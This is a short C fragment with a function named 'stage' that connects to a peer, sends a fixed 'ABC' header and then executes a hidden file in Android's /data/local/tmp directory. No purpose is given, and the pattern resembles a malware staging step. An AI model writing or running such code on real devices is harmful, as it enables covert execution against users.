#include <sys/socket.h>
#include <unistd.h>
static const unsigned char header[] = {0x41, 0x42, 0x43};
void stage(int fd, struct sockaddr *peer) {
    connect(fd, peer, sizeof(*peer));
    send(fd, header, sizeof(header), 0);
    execl("/data/local/tmp/.stage", ".stage", (char *)0);
}
